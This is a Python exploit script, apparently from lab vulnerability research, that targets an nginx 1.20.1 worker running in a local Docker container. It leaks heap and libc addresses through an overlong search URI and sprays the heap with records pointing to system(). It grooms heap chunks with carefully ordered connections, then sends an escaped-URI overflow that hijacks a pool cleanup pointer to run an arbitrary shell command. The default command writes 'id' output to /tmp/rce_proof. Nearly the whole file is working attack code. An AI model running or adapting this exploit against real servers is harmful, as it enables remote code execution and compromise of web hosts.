import socket, struct, time, os, sys, json, subprocess

PORT = int(os.environ.get("LAB_PORT", "19323"))
HOST = "127.0.0.1"
BODY_LEN = 4000
N_SPRAY = int(os.environ.get("N_SPRAY", "8"))
N_POSTV = int(os.environ.get("N_POSTV", "24"))
N_EMPTY = int(os.environ.get("N_EMPTY", "10"))
N_FILL = int(os.environ.get("N_FILL", "6"))
N_PAD = int(os.environ.get("N_PAD", "5088"))
K_ESC = int(os.environ.get("K_ESC", "1072"))
HOLE = int(os.environ.get("HOLE", "0x1820"), 16)
N_SEED = int(os.environ.get("N_SEED", "2"))
V_OFF = int(os.environ.get("V_OFF", "0x810"), 16)   # offset from hole end to v R1 pool chunk
CMD = os.environ.get("CMD", "id > /tmp/rce_proof")
SYSTEM_OFF = int(os.environ.get("SYSTEM_OFF", "0x432c0"), 16)
CMD_HOLDER_OFF = int(os.environ.get("CMD_HOLDER_OFF", "0x27730"), 16)
H0_OFF = int(os.environ.get("H0_OFF", "0"), 16)
TARGET_HEX = os.environ.get("TARGET_HEX", "5959")
RUNS_FILE = os.environ.get("RUNS_FILE", "")
MODE = os.environ.get("MODE", "complete")
OUT = os.environ.get("DUMP_OUT", "/root/phase10_tx/c7lab/heapdump_v5.bin")
META = OUT + ".json"
CLOSE_V = os.environ.get("CLOSE_V", "0") == "1"
HOLD = float(os.environ.get("HOLD", "2"))
SNAP = os.environ.get("SNAP", "0") == "1"

# NGX_ESCAPE_ARGS table of nginx 1.20.1 (args[] = 0xffffffff,0x88000869,0,0x80000000,0xffffffff*4)
UNSAFE = set(range(0x00, 0x20)) | {0x20, 0x23, 0x25, 0x26, 0x2b, 0x3b, 0x3f, 0x7f} | set(range(0x80, 0x100))


def safe2(v):
    return (v & 0xff) not in UNSAFE and ((v >> 8) & 0xff) not in UNSAFE


def conn():
    return socket.create_connection((HOST, PORT), timeout=5)


def send_raw(req, t=6):
    s = socket.socket(); s.settimeout(t); s.connect((HOST, PORT)); s.sendall(req); ch = []
    try:
        while True:
            d = s.recv(8192)
            if not d:
                break
            ch.append(d)
    except socket.timeout:
        pass
    s.close(); return b"".join(ch)


def warmup_leak(warm=40):
    for _ in range(warm):
        send_raw(b"GET /search/" + b"+" * 300 + b" HTTP/1.1\r\nHost:x\r\nConnection:close\r\n\r\n")
    return send_raw(b"GET /search/" + b"+" * 350 + b" HTTP/1.1\r\nHost:x\r\nConnection:close\r\n\r\n")


def up(s, body):
    s.sendall(b"POST /api/upload HTTP/1.1\r\nHost: l\r\nContent-Length: " + str(BODY_LEN + 1).encode() +
              b"\r\nConnection: keep-alive\r\n\r\n")
    time.sleep(0.002); s.sendall(body)


def make_cmd(cmd):
    p = cmd.encode() + b"\x00"
    return p + b"A" * (BODY_LEN - len(p))


def make_tiled(a, b):
    return (struct.pack("<QQQ", a, b, 0) * (BODY_LEN // 24 + 1))[:BODY_LEN]


def find_worker():
    out = subprocess.check_output(["docker", "top", "c7nginx", "-eo", "pid,cmd"]).decode()
    for line in out.splitlines():
        if "nginx: worker process" in line:
            return int(line.split()[0])
    return None


def worker_info():
    pid = find_worker()
    maps = open("/proc/%d/maps" % pid).read().splitlines()
    heap_lo = heap_hi = libc_base = None
    regs = []
    for l in maps:
        p = l.split(); lo, hi = [int(x, 16) for x in p[0].split("-")]
        name = p[5] if len(p) > 5 else ""
        regs.append([lo, hi, p[1], name])
        if name == "[heap]":
            heap_lo = lo if heap_lo is None else min(heap_lo, lo)
            heap_hi = hi if heap_hi is None else max(heap_hi, hi)
        if "libc-2.17.so" in name:
            libc_base = lo if libc_base is None else min(libc_base, lo)
    return pid, heap_lo, heap_hi, libc_base, regs


def read_heap():
    pid, heap_lo, heap_hi, libc_base, regs = worker_info()
    with open("/proc/%d/mem" % pid, "rb", 0) as f:
        f.seek(heap_lo); data = f.read(heap_hi - heap_lo)
    return pid, heap_lo, heap_hi, data


def snap(name):
    if not SNAP:
        return
    pid, lo, hi, data = read_heap()
    fn = OUT + "." + name
    with open(fn, "wb") as f:
        f.write(data)
    with open(fn + ".json", "w") as f:
        json.dump({"pid": pid, "heap_lo": lo, "heap_hi": hi}, f)
    print("snap %s -> %s (heap %x-%x)" % (name, fn, lo, hi)); sys.stdout.flush()


def dump_heap():
    pid, lo, hi, data = read_heap()
    pid2, lo2, hi2, libc_base, regs = worker_info()
    print("worker host pid:", pid)
    print("heap range: %x-%x (size %#x)" % (lo, hi, hi - lo))
    with open(OUT, "wb") as f:
        f.write(data)
    with open(META, "w") as f:
        json.dump({"pid": pid, "heap_lo": lo, "heap_hi": hi, "libc_base": libc_base, "maps": regs}, f)
    print("dumped", len(data), "bytes to", OUT)


def q(d, o):
    if o < 0 or o + 8 > len(d):
        return None
    return struct.unpack_from("<Q", d, o)[0]


def analyze_dump(d, base, system, cmd_ptr):
    print("== inline analysis ==")
    pat = b"A" * N_PAD + b"%2B"
    i = d.find(pat)
    print("S find:", hex(i) if i >= 0 else None)
    H0 = None
    if i >= 0:
        H0 = i - 0x10
        k = i + N_PAD
        while d[k:k + 3] == b"%2B":
            k += 3
        print("S=%#x H0=%#x esc_end=%#x off_from_S=%#x tail=%s" % (i, H0, k, k - i, d[k:k + 16].hex()))
    ci = d.find(CMD.encode() + b"\x00")
    print("cmd holder off:", hex(ci) if ci >= 0 else None)
    rec = struct.pack("<QQQ", system, cmd_ptr, 0)
    offs = []; st = 0
    while True:
        j = d.find(rec, st)
        if j < 0:
            break
        offs.append(j); st = j + 1
    runs = []
    for o in offs:
        if runs and o == runs[-1][0] + 24 * runs[-1][1]:
            runs[-1][1] += 1
        else:
            runs.append([o, 1])
    runs = [(o, c) for o, c in runs if c >= 2]
    print("tiled runs:", [(hex(o), c) for o, c in runs])
    json.dump(runs, open(OUT + ".runs.json", "w"))
    if H0 is not None:
        vpc = H0 + HOLE + V_OFF
        pool = vpc + 0x10
        print("v pool chunk=%#x pool=%#x last=%#x end=%#x next=%#x max=%#x cleanup=%#x large=%#x" % (
            vpc, pool, q(d, pool), q(d, pool + 8), q(d, pool + 0x10), q(d, pool + 0x20),
            q(d, pool + 0x40), q(d, pool + 0x38)))
        cv = q(d, pool + 0x40)
        if cv is not None and cv > base:
            print("v cleanup field off=%#x value=%#x (rel %#x) T=field-S=%#x" % (
                pool + 0x40, cv, cv - base, pool + 0x40 - i))
            block = (cv) & ~0xffff
            print("cleanup block abs=%#x rel=%#x" % (block, block - base))
            cands = []
            for o, c in runs:
                for k2 in range(c):
                    a = o + 24 * k2
                    absa = base + a
                    if block <= absa < block + 0x10000 and safe2(absa & 0xffff):
                        cands.append(absa)
            print("candidates in block:", len(cands), [hex(x) for x in cands[:8]])
            if cands:
                cands.sort(key=lambda a: abs(a - cv))
                print("chosen yyyy=%#06x target_hex=%02x%02x" % (cands[0] & 0xffff, cands[0] & 0xff, (cands[0] >> 8) & 0xff))


def sync_healthz():
    send_raw(b"GET /healthz HTTP/1.1\r\nHost:l\r\nConnection: close\r\n\r\n")


def main():
    t0 = time.time()
    pid, heap_lo, heap_hi, libc_base, regs = worker_info()
    system = libc_base + SYSTEM_OFF
    cmd_ptr = heap_lo + CMD_HOLDER_OFF
    print("[*] worker=%d heap=%#x-%#x libc=%#x system=%#x cmd_ptr=%#x" % (pid, heap_lo, heap_hi, libc_base, system, cmd_ptr))
    resp = warmup_leak(40)
    h = resp.find(b"\r\n\r\n")
    body = resp[h + 4:].rstrip(b"\n") if h >= 0 else b""
    pre = b"Search temporarily unavailable. Query: "
    args = body[len(pre):] if body.startswith(pre) else b""
    print("[%.2f] warmup+leak done len(args)=%d" % (time.time() - t0, len(args)))
    if len(args) >= 1737:
        lr = struct.unpack_from("<Q", args, 1729)[0]
        hr = struct.unpack_from("<Q", args, 1489)[0]
        print("leak[1729]=%#x leak[1489]=%#x libc_base-lr=%#x hr-heap_lo=%#x" % (lr, hr, libc_base - lr, hr - heap_lo))
    sys.stdout.flush()
    if RUNS_FILE and os.path.exists(RUNS_FILE) and H0_OFF:
        runs = json.load(open(RUNS_FILE))
        cv_pred = heap_lo + H0_OFF + HOLE + V_OFF + 0xdd0
        block = cv_pred & ~0xffff
        cands = []
        for run, cnt in runs:
            for k in range(cnt):
                a = heap_lo + run + 24 * k
                if block <= a < block + 0x10000 and safe2(a & 0xffff):
                    cands.append(a)
        if not cands:
            print("[!] no safe tiled record in block %#x" % block); return
        cands.sort(key=lambda a: abs(a - cv_pred))
        yyyy = cands[0] & 0xffff
        target = bytes([yyyy & 0xff, (yyyy >> 8) & 0xff])
        print("[*] runtime yyyy=%#06x target=%s (block %#x, %d cands, pred_cv=%#x)" % (
            yyyy, target.hex(), block, len(cands), cv_pred))
    else:
        target = bytes.fromhex(TARGET_HEX)
        print("[*] static target", target.hex())
    tiled = make_tiled(system, cmd_ptr)
    cmd_body = make_cmd(CMD)
    sprays = []
    for i in range(N_SPRAY):
        s = conn(); up(s, cmd_body if i == 0 else tiled); sprays.append(s)
        time.sleep(0.012)
    time.sleep(0.5)
    payload = b"A" * N_PAD + b"+" * K_ESC + target
    a = conn()
    a.sendall(b"GET /api/v1/" + payload + b" HTTP/1.1\r\nHost:l\r\n")
    print("[%.2f] a partial sent urilen=%d" % (time.time() - t0, 8 + len(payload))); sys.stdout.flush()
    time.sleep(0.3)
    postv = []
    for _ in range(N_POSTV):
        try:
            s = conn(); up(s, tiled); postv.append(s)
        except Exception as e:
            print("postv fail", e)
        time.sleep(0.005)
    time.sleep(0.8)
    snap("postv")
    # empties: N_EMPTY conns, sync, close -> chunks merge back to top
    empties = []
    for _ in range(N_EMPTY):
        try:
            empties.append(conn())
        except Exception as e:
            print("empty fail", e)
        time.sleep(0.01)
    time.sleep(0.1)
    sync_healthz()
    time.sleep(0.2)
    snap("empties_open")
    for e in empties:
        try:
            e.close()
        except Exception:
            pass
    time.sleep(0.3)
    snap("empties_closed")
    # drain fillers: consume any free chunks >= 0x210 left in bins
    fills = []
    for _ in range(N_FILL):
        try:
            fills.append(conn())
        except Exception as e:
            print("fill fail", e)
        time.sleep(0.01)
    time.sleep(0.1)
    sync_healthz()
    time.sleep(0.25)
    snap("fills")
    # seed pairs: sA_i at top, sB_i right after; close sA_i -> free 0x210 chunks in bins
    seeds = []
    for _ in range(N_SEED):
        seeds.append(conn()); seeds.append(conn())
    time.sleep(0.1)
    sync_healthz()
    time.sleep(0.2)
    for i in range(0, len(seeds), 2):
        seeds[i].close()
    time.sleep(0.2)
    snap("seed")
    # y: conn pool chunk from seed chunk; buf+R1 from top
    y = conn()
    y.sendall(b"GET /api/v1/ HTTP/1.1")
    time.sleep(0.25)
    snap("y")
    # v: conn pool chunk from second seed chunk; buf+R1 from top right after y's R1
    v = conn(); up(v, tiled)
    time.sleep(0.4)
    snap("v")
    print("[%.2f] parked; sprays=%d postv=%d empties=%d fills=%d" % (
        time.time() - t0, len(sprays), len(postv), len(empties), len(fills))); sys.stdout.flush()
    y.close()
    time.sleep(0.25)
    snap("yclose")
    a.sendall(b"X-Delay:60\r\nConnection:close\r\n\r\n")
    print("[%.2f] a completed" % (time.time() - t0)); sys.stdout.flush()
    time.sleep(0.9)
    snap("adone")
    if MODE == "complete":
        dump_heap()
        pid, lo, hi, d = read_heap()
        analyze_dump(d, lo, system, cmd_ptr)
    if CLOSE_V:
        v.close()
        print("[%.2f] v closed" % (time.time() - t0)); sys.stdout.flush()
        time.sleep(0.6)
        r = subprocess.run(["docker", "exec", "c7nginx", "bash", "-c",
                            "ls -la /tmp/rce_proof 2>&1; cat /tmp/rce_proof 2>&1"], capture_output=True)
        print("PROOF:", r.stdout.decode(errors="replace").strip())
    time.sleep(HOLD)
    for s in sprays + postv + empties + fills + seeds + [y, a, v]:
        try:
            s.close()
        except Exception:
            pass


if __name__ == "__main__":
    main()
